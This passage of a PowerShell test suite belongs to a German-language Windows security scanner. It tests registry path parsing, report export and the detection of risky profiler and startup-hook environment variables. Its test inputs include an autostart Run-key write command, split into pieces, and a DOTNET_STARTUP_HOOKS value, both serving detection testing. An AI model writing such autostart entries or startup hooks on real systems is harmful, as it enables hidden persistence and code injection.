        Assert-WaechterGleich $null (Get-WaechterDateiHash -Pfad '%WAECHTER_TEST_VN%\x.exe') 'kein Zugriff'
        Assert-WaechterGleich $null (Resolve-WaechterProgrammPfad '%WAECHTER_TEST_VN%\x.exe' -NurWennExistiert) 'Resolve -NurWennExistiert: kein Ziel'
    } finally {
        foreach ($n in $namen) { [Environment]::SetEnvironmentVariable($n, [NullString]::Value, $prozess) }
        Remove-WaechterTestOrdner $ordner
    }
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'ExpandEnvironmentVariables nirgends in lib, modules und Waechter.ps1 (Expand-WaechterUmgebung ersetzt mit eigener Tabelle)' -Skript {
    $namen = [string[]]@('ExpandEnvironmentVariables', 'ExpandEnvironmentStrings')
    $suche = {
        param($Ast, [string]$Kurz)
        $gefunden = [System.Collections.Generic.List[string]]::new()
        $texte = $Ast.FindAll({ param($k) $k -is [System.Management.Automation.Language.StringConstantExpressionAst] -or $k -is [System.Management.Automation.Language.ExpandableStringExpressionAst] }, $true)
        foreach ($t in $texte) {
            $wert = [string]$t.Value
            foreach ($n in $namen) { if ($wert.IndexOf($n, [System.StringComparison]::OrdinalIgnoreCase) -ge 0) { $gefunden.Add(($Kurz + ':' + $t.Extent.StartLineNumber)); break } }
        }
        return , $gefunden
    }
    $tok = $null; $err = $null
    $probe = [System.Management.Automation.Language.Parser]::ParseInput(('$a = [Environment]::' + $namen[0] + '($x)' + "`n" + '$b = ''' + $namen[1] + ''''), [ref]$tok, [ref]$err)
    Assert-WaechterGleich 2 (& $suche $probe 'Probe').Count 'Gegenprobe: Methode und Text gefunden'
    $dateien = [System.Collections.Generic.List[string]]::new()
    foreach ($art in @('Lib', 'Module')) { foreach ($d in [System.IO.Directory]::GetFiles((Get-WaechterPfad -Art $art), '*.ps1')) { $dateien.Add($d) } }
    $dateien.Add([System.IO.Path]::Combine((Get-WaechterPfad -Art Basis), 'Waechter.ps1'))
    Assert-WaechterWahr ($dateien.Count -ge 4) ('Dateien: ' + $dateien.Count)
    $stellen = [System.Collections.Generic.List[string]]::new()
    foreach ($datei in $dateien) {
        Assert-WaechterWahr ([System.IO.File]::Exists($datei)) ('vorhanden: ' + $datei)
        $tok = $null; $err = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($datei, [ref]$tok, [ref]$err)
        foreach ($s in (& $suche $ast ([System.IO.Path]::GetFileName($datei)))) { $stellen.Add($s) }
    }
    Assert-WaechterGleich 0 $stellen.Count ('ExpandEnvironmentVariables/-Strings im Code: ' + ($stellen -join '; '))
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'Register-WaechterGemeldet und Test-WaechterGemeldet in lib und modules immer mit -Schwere (AST)' -Skript {
    $namen = [System.Collections.Generic.HashSet[string]]::new([string[]]@('Register-WaechterGemeldet', 'Test-WaechterGemeldet'), [System.StringComparer]::OrdinalIgnoreCase)
    $pruefe = {
        param($Ast, [string]$Kurz)
        $erg = [pscustomobject]@{ Aufrufe = 0; Stellen = [System.Collections.Generic.List[string]]::new() }
        foreach ($c in $Ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true)) {
            $name = $c.GetCommandName()
            if ($null -eq $name -or -not $namen.Contains($name)) { continue }
            $erg.Aufrufe++
            $mit = $false
            foreach ($el in $c.CommandElements) {
                if ($el -is [System.Management.Automation.Language.CommandParameterAst] -and [string]::Equals($el.ParameterName, 'Schwere', [System.StringComparison]::OrdinalIgnoreCase)) { $mit = $true }
            }
            if (-not $mit) { $erg.Stellen.Add(($Kurz + ':' + $c.Extent.StartLineNumber + ' ' + $name)) }
        }
        return $erg
    }
    $zeilen = @(
        'Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $p',
        'Test-WaechterGemeldet @w',
        '& ''Register-WaechterGemeldet'' -Kontext $k -Art Datei -Schluessel $p',
        'test-waechtergemeldet -Kontext $k -Art Datei -Schluessel $p -Schwere Hoch',
        'Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $p -Schwere:$s',
        'if ((Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $p -SchwereX Hoch)) { }')
    $tok = $null; $err = $null
    $probe = & $pruefe ([System.Management.Automation.Language.Parser]::ParseInput(($zeilen -join "`n"), [ref]$tok, [ref]$err)) 'Probe'
    Assert-WaechterGleich 6 $probe.Aufrufe 'Gegenprobe: alle Aufrufe gesehen'
    Assert-WaechterGleichExakt 'Probe:1 Register-WaechterGemeldet|Probe:2 Test-WaechterGemeldet|Probe:3 Register-WaechterGemeldet|Probe:6 Test-WaechterGemeldet' ($probe.Stellen -join '|') 'Gegenprobe: Stellen ohne -Schwere'
    $dateien = [System.Collections.Generic.List[string]]::new()
    foreach ($art in @('Lib', 'Module')) { foreach ($d in [System.IO.Directory]::GetFiles((Get-WaechterPfad -Art $art), '*.ps1')) { $dateien.Add($d) } }
    Assert-WaechterWahr ($dateien.Count -ge 3) ('Dateien: ' + $dateien.Count)
    $aufrufe = 0
    $stellen = [System.Collections.Generic.List[string]]::new()
    foreach ($datei in $dateien) {
        $tok = $null; $err = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseFile($datei, [ref]$tok, [ref]$err)
        Assert-WaechterGleich 0 @($err).Count ('Parserfehler: ' + [System.IO.Path]::GetFileName($datei))
        $e = & $pruefe $ast ([System.IO.Path]::GetFileName($datei))
        $aufrufe += $e.Aufrufe
        foreach ($s in $e.Stellen) { $stellen.Add($s) }
    }
    Assert-WaechterWahr ($aufrufe -ge 30) ('Aufrufe gefunden: ' + $aufrufe)
    Assert-WaechterGleich 0 $stellen.Count ('ohne -Schwere: ' + ($stellen -join '; '))
}

Register-WaechterTest -Gruppe 'Qualitaet' -Name 'lib\Common.ps1 liest bekannte Ordner, Konto und Rechner nie aus der Prozessumgebung ($env:, GetEnvironmentVariable, CommonApplicationData)' -Skript {
    $datei = [System.IO.Path]::Combine((Get-WaechterPfad -Art Lib), 'Common.ps1')
    $tok = $null; $err = $null
    $ast = [System.Management.Automation.Language.Parser]::ParseFile($datei, [ref]$tok, [ref]$err)
    $namen = [System.Collections.Generic.HashSet[string]]::new([string[]]@('USERPROFILE', 'USERNAME', 'USERDOMAIN', 'COMPUTERNAME', 'ProgramData',
        'ALLUSERSPROFILE', 'PUBLIC', 'SystemDrive', 'SystemRoot', 'windir', 'APPDATA', 'LOCALAPPDATA', 'ProgramFiles', 'ProgramFiles(x86)',
        'ProgramW6432', 'CommonProgramFiles', 'HOMEDRIVE', 'HOMEPATH', 'OneDrive', 'ComSpec'), [System.StringComparer]::OrdinalIgnoreCase)
    $stellen = [System.Collections.Generic.List[string]]::new()
    $envGesehen = 0
    foreach ($v in $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.VariableExpressionAst] }, $true)) {
        $vp = $v.VariablePath
        if (-not ($vp.IsDriveQualified -and [string]::Equals($vp.DriveName, 'env', [System.StringComparison]::OrdinalIgnoreCase))) { continue }
        $envGesehen++
        $name = $vp.UserPath.Substring($vp.UserPath.IndexOf([char]':') + 1)
        if ($namen.Contains($name)) { $stellen.Add(('$env:' + $name + ' (Zeile ' + $v.Extent.StartLineNumber + ')')) }
    }
    foreach ($m in $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.InvokeMemberExpressionAst] }, $true)) {
        if (-not ($m.Member -is [System.Management.Automation.Language.StringConstantExpressionAst])) { continue }
        if (-not [string]::Equals([string]$m.Member.Value, 'GetEnvironmentVariable', [System.StringComparison]::OrdinalIgnoreCase)) { continue }
        $erstes = $null
        if ($null -ne $m.Arguments -and $m.Arguments.Count -gt 0) { $erstes = $m.Arguments[0] }
        if (-not ($erstes -is [System.Management.Automation.Language.StringConstantExpressionAst]) -or $namen.Contains([string]$erstes.Value)) {
            $stellen.Add(('GetEnvironmentVariable (Zeile ' + $m.Extent.StartLineNumber + ')'))
        }
    }
    foreach ($s in $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.StringConstantExpressionAst] }, $true)) {
        if ([string]::Equals([string]$s.Value, 'CommonApplicationData', [System.StringComparison]::OrdinalIgnoreCase)) { $stellen.Add(('CommonApplicationData (Zeile ' + $s.Extent.StartLineNumber + ')')) }
    }
    Assert-WaechterWahr ($envGesehen -ge 1) ('Gegenprobe: $env:-Zugriffe werden gefunden (' + $envGesehen + ')')
    Assert-WaechterGleich 0 $stellen.Count ('Prozessumgebung fuer bekannte Ordner/Konto: ' + ($stellen -join '; '))
}

Register-WaechterTest -Gruppe 'Common' -Name 'Selbstpruefung: Profiler-/Startup-Hook-Variablen der Prozessumgebung' -Skript {
    $namen = @('COMPlus_WaechterTest', 'COR_ENABLE_PROFILING', 'CORECLR_ENABLE_PROFILING', 'DOTNET_STARTUP_HOOKS', 'CORECLR_PROFILER_PATH_64')
    $alt = @{}
    foreach ($n in $namen) { $alt[$n] = [Environment]::GetEnvironmentVariable($n, 'Process') }
    try {
        [Environment]::SetEnvironmentVariable('COMPlus_WaechterTest', '0', 'Process')
        [Environment]::SetEnvironmentVariable('COR_ENABLE_PROFILING', '0', 'Process')
        [Environment]::SetEnvironmentVariable('CORECLR_ENABLE_PROFILING', '1', 'Process')
        [Environment]::SetEnvironmentVariable('DOTNET_STARTUP_HOOKS', 'C:\WaechterTest\gibt-es-nicht.dll', 'Process')
        [Environment]::SetEnvironmentVariable('CORECLR_PROFILER_PATH_64', '   ', 'Process')
        $r = Get-WaechterProzessUmgebungRisiken
        Assert-WaechterWahr ($r -is [array]) 'Rueckgabe ist ein Array (return ,)'
        $gefunden = @($r | ForEach-Object { $_.Name })
        Assert-WaechterEnthaelt $gefunden 'COMPlus_WaechterTest' 'COMPlus_* immer'
        Assert-WaechterEnthaelt $gefunden 'CORECLR_ENABLE_PROFILING' 'CORECLR_ENABLE_PROFILING=1'
        Assert-WaechterEnthaelt $gefunden 'DOTNET_STARTUP_HOOKS' 'DOTNET_STARTUP_HOOKS'
        Assert-WaechterFalsch ($gefunden -contains 'COR_ENABLE_PROFILING') 'COR_ENABLE_PROFILING=0 ist harmlos'
        Assert-WaechterFalsch ($gefunden -contains 'CORECLR_PROFILER_PATH_64') 'nur Leerzeichen zaehlt nicht'
        Assert-WaechterGleich 'C:\WaechterTest\gibt-es-nicht.dll' (@($r | Where-Object { $_.Name -eq 'DOTNET_STARTUP_HOOKS' })[0].Wert) 'Wert uebernommen'
    } finally {
        foreach ($n in $namen) {
            if ($null -eq $alt[$n]) { [Environment]::SetEnvironmentVariable($n, [NullString]::Value, 'Process') }
            else { [Environment]::SetEnvironmentVariable($n, $alt[$n], 'Process') }
        }
    }
    $nachher = Get-WaechterProzessUmgebungRisiken
    Assert-WaechterFalsch (@($nachher | ForEach-Object { $_.Name }) -contains 'COMPlus_WaechterTest') 'aufgeraeumt'
    Assert-WaechterGleich $null ([Environment]::GetEnvironmentVariable('COMPlus_WaechterTest', 'Process')) 'Testvariable entfernt'
}

Register-WaechterTest -Gruppe 'Common' -Name 'PS-5.1-Falle: Listen aus Common vertragen @($x) (kein New-Object fuer List[object])' -Skript {
    $v = $script:WaechterPruefFehler
    Assert-WaechterWahr (@($v).Count -ge 0) '$script:WaechterPruefFehler'
    $v = $script:WaechterIdMaterial
    Assert-WaechterWahr (@($v).Count -ge 0) '$script:WaechterIdMaterial'
    $proben = [ordered]@{
        'Get-WaechterProzessUmgebungRisiken' = { Get-WaechterProzessUmgebungRisiken }
        'Get-WaechterEigeneDateien'          = { Get-WaechterEigeneDateien }
        'Get-WaechterRegistryWerte'          = { Get-WaechterRegistryWerte -Pfad 'HKCU:\Environment' }
        'Get-WaechterPfadeAusBefehl'         = { Get-WaechterPfadeAusBefehl 'rundll32.exe C:\x\a.dll,Start' }
        'Get-WaechterProzessVorfahrenPfade'  = { Get-WaechterProzessVorfahrenPfade -ProzessId $PID }
        'Get-WaechterDateien.Dateien'        = { (Get-WaechterDateien -Wurzeln @((Get-WaechterPfad -Art Lib)) -Erweiterungen @('.ps1') -OhneAusschluesse).Dateien }
    }
    foreach ($name in $proben.Keys) {
        $wert = & $proben[$name]
        $anzahl = -1
        try { $anzahl = @($wert).Count } catch { throw ($name + ': @() warf ' + $_.Exception.Message) }
        Assert-WaechterWahr ($anzahl -ge 0) $name
    }
    $k = New-WaechterKontext -Modus Scan -KeineFragen -DatenOrdner (Join-Path (Get-WaechterPfad -Art Fixtures) 'nicht-angelegt')
    foreach ($feld in @('ProjektPfade', 'Ausschlusspfade')) {
        $wert = $k.$feld
        try { $null = @($wert).Count } catch { throw ('Kontext.' + $feld + ': @() warf ' + $_.Exception.Message) }
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Registry: lesen (HKCU\Environment) und Pfadformen' -Skript {
    $werte = Get-WaechterRegistryWerte -Pfad 'HKCU:\Environment'
    Assert-WaechterWahr (@($werte | Where-Object { $_.Name -eq 'TEMP' }).Count -eq 1) 'TEMP vorhanden'
    Assert-WaechterWahr (@($werte)[0].Schluessel -eq 'HKCU:\Environment') 'Schluessel in HKCU:\-Form'
    Assert-WaechterGleich 0 @(Get-WaechterRegistryWerte -Pfad 'HKCU:\Software\WaechterGibtEsNicht\X').Count 'fehlender Schluessel'
    Assert-WaechterWahr (@(Get-WaechterRegistryUnterschluessel -Pfad 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion') -contains 'Winlogon') 'Unterschluessel'
    Assert-WaechterGleich 'HKCU\Software\X' (ConvertTo-WaechterRegExePfad 'HKEY_CURRENT_USER\Software\X') 'reg.exe-Form'
    Assert-WaechterGleich 'HKLM:\SOFTWARE\X' (ConvertTo-WaechterPsRegPfad 'Registry::HKEY_LOCAL_MACHINE\SOFTWARE\X') 'PS-Form'
    Assert-WaechterGleich 'Registry::HKEY_USERS\S-1-5-18' (ConvertTo-WaechterProviderPfad 'HKU:\S-1-5-18') 'Provider-Form'
    Assert-WaechterWahr (Test-WaechterRegistrySchluessel 'HKCU:\Environment') 'existiert'
    Assert-WaechterGleich '0001abff' (ConvertTo-WaechterRegText ([byte[]](0, 1, 171, 255))) 'Binaer als Hex (klein, ohne Trennzeichen)'
    Assert-WaechterGleich '' (ConvertTo-WaechterRegText (New-Object byte[] 0)) 'leerer Binaerwert'
    Assert-WaechterGleich "a`nb" (ConvertTo-WaechterRegText ([string[]]@('a', 'b'))) 'MultiString'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Registry-Pfade wie Windows: kein stilles Kuerzen von Leerraum, Trennern und NUL, bei Zweifel alle Lesarten' -Skript {
    $nul = [string][char]0
    $pruefe = {
        param([string]$Pfad, [string]$Hive, [string]$Unter, [bool]$Exakt, [string[]]$Lesarten, [bool]$Gekuerzt)
        $t = Split-WaechterRegPfad $Pfad
        Assert-WaechterWahr ($null -ne $t) ('zerlegt: ' + $Pfad)
        Assert-WaechterGleichExakt $Hive ([string]$t.Hive) ('Hive: ' + $Pfad)
        Assert-WaechterGleichExakt $Unter ([string]$t.Unterpfad) ('Unterpfad: ' + $Pfad)
        Assert-WaechterGleich $Exakt ([bool]$t.Exakt) ('Exakt: ' + $Pfad)
        Assert-WaechterGleich $Gekuerzt ([bool]$t.Gekuerzt) ('Gekuerzt: ' + $Pfad)
        Assert-WaechterGleichExakt ($Lesarten -join '|') (@($t.Lesarten) -join '|') ('Lesarten: ' + $Pfad)
    }
    & $pruefe 'HKCU:\Software\X' 'HKCU' 'Software\X' $true @('Software\X') $false
    & $pruefe 'HKEY_LOCAL_MACHINE\SOFTWARE\X\' 'HKLM' 'SOFTWARE\X' $true @('SOFTWARE\X') $false
    & $pruefe 'Registry::HKEY_USERS\S-1-5-18' 'HKU' 'S-1-5-18' $true @('S-1-5-18') $false
    & $pruefe 'HKCU:\' 'HKCU' '' $true @('') $false
    & $pruefe 'HKCR' 'HKCR' '' $true @('') $false
    & $pruefe 'HKCU:\\Software' 'HKCU' '\Software' $false @('\Software', 'Software') $false
    & $pruefe 'HKCU:\Software\\X' 'HKCU' 'Software\\X' $false @('Software\\X', 'Software\X') $false
    & $pruefe 'HKCU:\Software\X\\' 'HKCU' 'Software\X\\' $false @('Software\X\\', 'Software\X') $false
    & $pruefe 'HKCU:\Software\Run ' 'HKCU' 'Software\Run ' $false @('Software\Run ', 'Software\Run') $false
    & $pruefe ('HKCU:\Software\Run\' + [char]9) 'HKCU' ('Software\Run\' + [char]9) $false @(('Software\Run\' + [char]9), 'Software\Run') $false
    & $pruefe ' HKCU:\Software\X' 'HKCU' 'Software\X' $false @('Software\X') $true
    & $pruefe ('HKCU:\Software\Run' + $nul + 'x') 'HKCU' ('Software\Run' + $nul + 'x') $false @(('Software\Run' + $nul + 'x'), 'Software\Run') $false
    & $pruefe ('HKCU:\Software\Run' + [char]0xA0) 'HKCU' ('Software\Run' + [char]0xA0) $true @(('Software\Run' + [char]0xA0)) $false
    foreach ($kein in @($null, '', '   ', 'HKCUX\Software', 'C:\Windows', ('H' + [char]0x212A + 'LM\SOFTWARE'))) {
        Assert-WaechterWahr ($null -eq (Split-WaechterRegPfad $kein)) ('kein Registry-Pfad: ' + $kein)
    }
    Assert-WaechterGleichExakt 'HKCU:\Software\Run \' (ConvertTo-WaechterPsRegPfad 'HKEY_CURRENT_USER\Software\Run ') 'PS-Form mit Leerraum am Ende: ein \ dahinter, Rundlauf exakt'
    $rund = Split-WaechterRegPfad (ConvertTo-WaechterPsRegPfad 'HKEY_CURRENT_USER\Software\Run ')
    Assert-WaechterWahr ($rund.Exakt -and [string]::Equals('Software\Run ', [string]$rund.Unterpfad, [System.StringComparison]::Ordinal)) 'Rundlauf ueber Split-WaechterRegPfad: genau dieser Unterpfad, Exakt'
    Assert-WaechterGleichExakt 'HKCU:\\Software' (ConvertTo-WaechterPsRegPfad 'HKCU:\\Software') 'PS-Form mit fuehrendem Trenner'
    Assert-WaechterGleichExakt 'HKCU\Software\X' (ConvertTo-WaechterRegExePfad 'HKCU:\Software\X\') 'ein Trenner am Ende faellt weg wie bei Windows'
    Assert-WaechterWahr (Test-WaechterRegistrySchluessel -Pfad 'HKCU:\Software') 'HKCU:\Software'
    Assert-WaechterWahr (Test-WaechterRegistrySchluessel -Pfad 'HKCU:\Software\') 'ein Trenner am Ende'
    Assert-WaechterFalsch (Test-WaechterRegistrySchluessel -Pfad 'HKCU:\\Software') 'fuehrender Trenner: Windows findet ihn nicht'
    Assert-WaechterFalsch (Test-WaechterRegistrySchluessel -Pfad 'HKCU:\Software\\Microsoft') 'doppelter Trenner wird nicht zusammengezogen'
    Assert-WaechterFalsch (Test-WaechterRegistrySchluessel -Pfad ' HKCU:\Software') 'Leerraum vor der Wurzel'
    Assert-WaechterFalsch (Test-WaechterRegistrySchluessel -Pfad ('HKCU:\Software' + $nul + 'x')) 'NUL: nicht abgeschnitten'
    $mit = New-WaechterTestRegistrySchluessel -Name 'RegLesart\Lauf '
    Assert-WaechterWahr ($mit.EndsWith('Lauf ', [System.StringComparison]::Ordinal)) 'Testschluessel mit Leerzeichen'
    Set-WaechterTestRegistryWert -Schluessel $mit -Name 'Probe' -Wert 'Write-Output test'
    Assert-WaechterWahr (Test-WaechterRegistrySchluessel -Pfad $mit) 'Schluessel mit Leerzeichen am Ende'
    Assert-WaechterFalsch (Test-WaechterRegistrySchluessel -Pfad $mit.TrimEnd()) 'ohne Leerzeichen ein anderer (fehlender) Schluessel'
    $werte = @(Get-WaechterRegistryWerte -Pfad $mit)
    Assert-WaechterGleich 1 $werte.Count 'Wert gelesen'
    Assert-WaechterGleichExakt ($mit + '\') ([string]$werte[0].Schluessel) 'Schluessel in HKCU:\-Form mit Leerzeichen: ein \ dahinter'
    Assert-WaechterWahr (Test-WaechterRegistrySchluessel -Pfad ([string]$werte[0].Schluessel)) 'Rundlauf: die PS-Form oeffnet genau diesen Schluessel'
    Assert-WaechterGleichExakt 'Write-Output test' (Get-WaechterRegistryWert -Pfad $mit -Name 'Probe') 'Wert'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Registry-Pfade wie PowerShell: im Laufwerk HIVE: trennt / wie \, . und .. bleiben Bestandteile, HIVE:Teil ist laufwerksrelativ und nie Exakt' -Skript {
    $pruefe = {
        param([string]$Pfad, [string]$Hive, [string]$Unter, [bool]$Exakt, [string[]]$Lesarten, [bool]$Relativ)
        $t = Split-WaechterRegPfad $Pfad
        Assert-WaechterWahr ($null -ne $t) ('zerlegt: ' + $Pfad)
        Assert-WaechterGleichExakt $Hive ([string]$t.Hive) ('Hive: ' + $Pfad)
        Assert-WaechterGleichExakt $Unter ([string]$t.Unterpfad) ('Unterpfad: ' + $Pfad)
        Assert-WaechterGleich $Exakt ([bool]$t.Exakt) ('Exakt: ' + $Pfad)
        Assert-WaechterGleich $Relativ ([bool]$t.Relativ) ('Relativ: ' + $Pfad)
        Assert-WaechterFalsch ([bool]$t.Gekuerzt) ('Gekuerzt: ' + $Pfad)
        Assert-WaechterGleichExakt ($Lesarten -join '|') (@($t.Lesarten) -join '|') ('Lesarten: ' + $Pfad)
    }
    & $pruefe 'HKCU:/Software' 'HKCU' 'Software' $true @('Software') $false
    & $pruefe 'HKCU:/' 'HKCU' '' $true @('') $false
    & $pruefe 'HKCU:/Software/Microsoft' 'HKCU' 'Software/Microsoft' $false @('Software/Microsoft', 'Software\Microsoft') $false
    & $pruefe 'HKCU:\Software/Microsoft' 'HKCU' 'Software/Microsoft' $false @('Software/Microsoft', 'Software\Microsoft') $false
    & $pruefe 'HKCU://Software' 'HKCU' '/Software' $false @('/Software', 'Software') $false
    & $pruefe 'hklm:/SOFTWARE/WaechterTest/' 'HKLM' 'SOFTWARE/WaechterTest/' $false @('SOFTWARE/WaechterTest/', 'SOFTWARE\WaechterTest') $false
    & $pruefe 'HKCU:\Software\..\Software\Microsoft' 'HKCU' 'Software\..\Software\Microsoft' $true @('Software\..\Software\Microsoft') $false
    & $pruefe 'HKCU:\Software\Microsoft\.' 'HKCU' 'Software\Microsoft\.' $true @('Software\Microsoft\.') $false
    & $pruefe 'HKCU:/Software/../Microsoft' 'HKCU' 'Software/../Microsoft' $false @('Software/../Microsoft', 'Software\..\Microsoft') $false
    & $pruefe 'HKCU:Software\Microsoft' 'HKCU' 'Software\Microsoft' $false @('Software\Microsoft') $true
    & $pruefe 'HKLM:SOFTWARE/Microsoft' 'HKLM' 'SOFTWARE/Microsoft' $false @('SOFTWARE/Microsoft', 'SOFTWARE\Microsoft') $true
    & $pruefe 'HKCU:..\Software' 'HKCU' '..\Software' $false @('..\Software') $true
    & $pruefe 'HKCU:Environment' 'HKCU' 'Environment' $false @('Environment') $true
    $ds = [string][char]0x2215
    & $pruefe ('HKCU:' + $ds + 'Software') 'HKCU' ($ds + 'Software') $false @(($ds + 'Software')) $true
    & $pruefe 'Registry::\HKEY_CURRENT_USER\Software' 'HKCU' 'Software' $true @('Software') $false
    & $pruefe 'Microsoft.PowerShell.Core\Registry::\HKEY_CURRENT_USER\Software' 'HKCU' 'Software' $true @('Software') $false
    & $pruefe 'Registry::HKEY_CURRENT_USER\Software/Microsoft' 'HKCU' 'Software/Microsoft' $true @('Software/Microsoft') $false
    & $pruefe 'Registry::HKEY_CURRENT_USER\Software\..\Software' 'HKCU' 'Software\..\Software' $true @('Software\..\Software') $false
    & $pruefe 'HKEY_CURRENT_USER\Software/Microsoft' 'HKCU' 'Software/Microsoft' $true @('Software/Microsoft') $false
    & $pruefe 'HKCU:\Software\Microsoft' 'HKCU' 'Software\Microsoft' $true @('Software\Microsoft') $false
    foreach ($kein in @('Registry::\\HKEY_CURRENT_USER\Software', 'Registry::HKEY_CURRENT_USER/Software', 'Registry::/HKEY_CURRENT_USER\Software', 'HKCU/Software', ('H' + [char]0x212A + 'CU:/Software'), ('H' + [char]0x212A + 'CU:Software'))) {
        Assert-WaechterWahr ($null -eq (Split-WaechterRegPfad $kein)) ('kein Registry-Pfad: ' + $kein)
    }
    Assert-WaechterWahr (Test-WaechterRegistrySchluessel -Pfad 'HKCU:/Software') 'HKCU:/Software wie HKCU:\Software'
    Assert-WaechterWahr (Test-WaechterRegistrySchluessel -Pfad 'Registry::\HKEY_CURRENT_USER\Software') 'Registry::\HKEY_CURRENT_USER\Software'
    Assert-WaechterGleichExakt 'HKCU:\Software' (ConvertTo-WaechterPsRegPfad 'HKCU:/Software') 'Vertragsform aus HKCU:/'
    $lauf = Join-WaechterTestText @('Set-ItemProperty HKCU:/Software/Microsoft/Windows/CurrentVersion/R', 'un -Name WaechterTest -Value notepad.exe')
    Assert-WaechterEnthaelt (Test-WaechterBefehl -Text $lauf).Indikatoren 'autostart-run' 'Run-Schluessel mit /'
    $t = Split-WaechterRegPfad ($lauf.Split(' ')[1])
    Assert-WaechterEnthaelt @($t.Lesarten) (Join-WaechterTestText @('Software\Microsoft\Windows\CurrentVersion\R', 'un')) 'PowerShell-Lesart des Run-Schluessels'
    Assert-WaechterEnthaelt (Test-WaechterBefehl -Text 'Get-ItemProperty HKCU:Environment').Indikatoren 'environment-lesen' 'HKCU:Environment'
    Assert-WaechterEnthaelt (Test-WaechterBefehl -Text 'Get-ItemProperty HKCU:/Environment').Indikatoren 'environment-lesen' 'HKCU:/Environment'
    Assert-WaechterFalsch ((Test-WaechterBefehl -Text 'Write-Output https://example.invalid/currentversion/run').Indikatoren -contains 'autostart-run') 'Gegenprobe: Adresse ohne Schreibbefehl'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Lauf-Cache: Aufgabenliste einmal pro Lauf (Get-WaechterAufgabenListe)' -Skript {
    $k = New-WaechterKontext -Modus Scan -KeineFragen -DatenOrdner (Join-Path (Get-WaechterPfad -Art Fixtures) 'nicht-angelegt')
    $a = Get-WaechterAufgabenListe -Kontext $k
    Assert-WaechterWahr ($a -is [array]) 'Array (return ,)'
    Assert-WaechterWahr ($a.Count -gt 0) ('Aufgaben gefunden: ' + $a.Count)
    Assert-WaechterWahr ($null -ne $a[0].PSObject.Properties['TaskPath'] -and $null -ne $a[0].PSObject.Properties['TaskName']) 'TaskPath/TaskName'
    $uhr = [System.Diagnostics.Stopwatch]::StartNew()
    $b = Get-WaechterAufgabenListe -Kontext $k
    Assert-WaechterWahr ([object]::ReferenceEquals($a, $b)) 'zweiter Aufruf aus dem Kontext-Cache'
    Assert-WaechterWahr ($uhr.ElapsedMilliseconds -lt 100) ('Cache schnell: ' + $uhr.ElapsedMilliseconds + ' ms')
    $k2 = New-WaechterKontext -Modus Scan -KeineFragen -DatenOrdner (Join-Path (Get-WaechterPfad -Art Fixtures) 'nicht-angelegt')
    Assert-WaechterFalsch $k2.Cache.ContainsKey('Waechter.Aufgaben') 'neuer Kontext = neuer Cache'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Kontext, Zaehlung, Bericht-JSON Rundreise' -Skript {
    $ordner = New-WaechterTestOrdner 'bericht'
    try {
        $k = New-WaechterKontext -Modus Scan -Tage 7 -DatenOrdner (Join-Path $ordner 'daten') -KeineFragen
        foreach ($feld in @('IstAdmin', 'Tage', 'Stichtag', 'Schnell', 'ProjektPfade', 'DatenOrdner', 'BerichtOrdner', 'QuarantaeneOrdner', 'Ausschlusspfade', 'Startzeit', 'Cache', 'Ausgabe', 'Fragen', 'MaxTextDateiBytes', 'ProjektZeitlimitSek', 'Computername', 'Benutzername', 'Benutzerprofil', 'Hinweise')) {
            Assert-WaechterWahr ($null -ne $k.PSObject.Properties[$feld]) ('Kontextfeld ' + $feld)
        }
        Assert-WaechterFalsch $k.Fragen 'KeineFragen'
        Assert-WaechterGleichExakt ([Environment]::MachineName) $k.Computername 'Computername aus [Environment]'
        Assert-WaechterGleichExakt ([Environment]::UserName) $k.Benutzername 'Benutzername aus [Environment]'
        Assert-WaechterGleichExakt ([Environment]::GetFolderPath([Environment+SpecialFolder]::UserProfile, [Environment+SpecialFolderOption]::DoNotVerify)) $k.Benutzerprofil 'Benutzerprofil aus GetFolderPath'
        Assert-WaechterWahr ($k.Hinweise -is [string[]]) 'Hinweise: string[]'
        $hinweise = [System.Collections.Generic.List[string]]::new()
        $standard = @(Get-WaechterStandardProjektPfade -Hinweise $hinweise)
        Assert-WaechterGleichExakt (@(Get-WaechterStandardProjektPfade) -join '|') ($standard -join '|') 'Standard-Projektordner mit und ohne -Hinweise gleich'
        $f1 = New-WaechterFund -Modul Projekte -Kategorie 'K' -Schwere Kritisch -Titel 'T' -Beschreibung 'B' -Ort 'C:\p\x.vcxproj' -Zeile 3 -Aktion (New-WaechterAktion -Typ DateiBereinigen -Pfad 'C:\p\x.vcxproj' -Methode XmlElement -Details @{ DateiHash = ('b' * 64); Zeile = 3; Ausschnitt = 'x'; XPath = '//*' })
        $f2 = New-WaechterFund -Modul System -Kategorie 'K' -Schwere Info -Titel 'T' -Beschreibung 'B' -Ort 'O'
        $z = Get-WaechterZaehlung @($f1, $f2)
        Assert-WaechterGleich 1 $z.Kritisch 'Zaehlung Kritisch'
        $pfad = Export-WaechterBerichtJson -Funde @($f1, $f2) -Kontext $k -Module @([ordered]@{ Name = 'Projekte'; Status = 'fertig' }) -DauerMs 5
        Assert-WaechterWahr ([System.IO.Path]::GetFileName($pfad) -match '^Bericht_20\d{6}_\d{6}\.json$') 'Dateiname'
        Assert-WaechterGleich $pfad (Get-WaechterNeuesterBericht) 'neuester Bericht'
        $kopf = Get-WaechterBerichtKopf -Pfad $pfad
        Assert-WaechterWahr ($kopf.Gueltig -and $kopf.Modus -eq 'Scan') 'Kopf gelesen'
        $b = Import-WaechterBerichtJson -Pfad $pfad
        Assert-WaechterGleich 2 @($b.Funde).Count 'Anzahl Funde'
        Assert-WaechterWahr ($b.Funde[0].Aktion -is [hashtable]) 'Aktion wieder Hashtable'
        Assert-WaechterGleich 'XmlElement' $b.Funde[0].Aktion.Methode 'Methode'
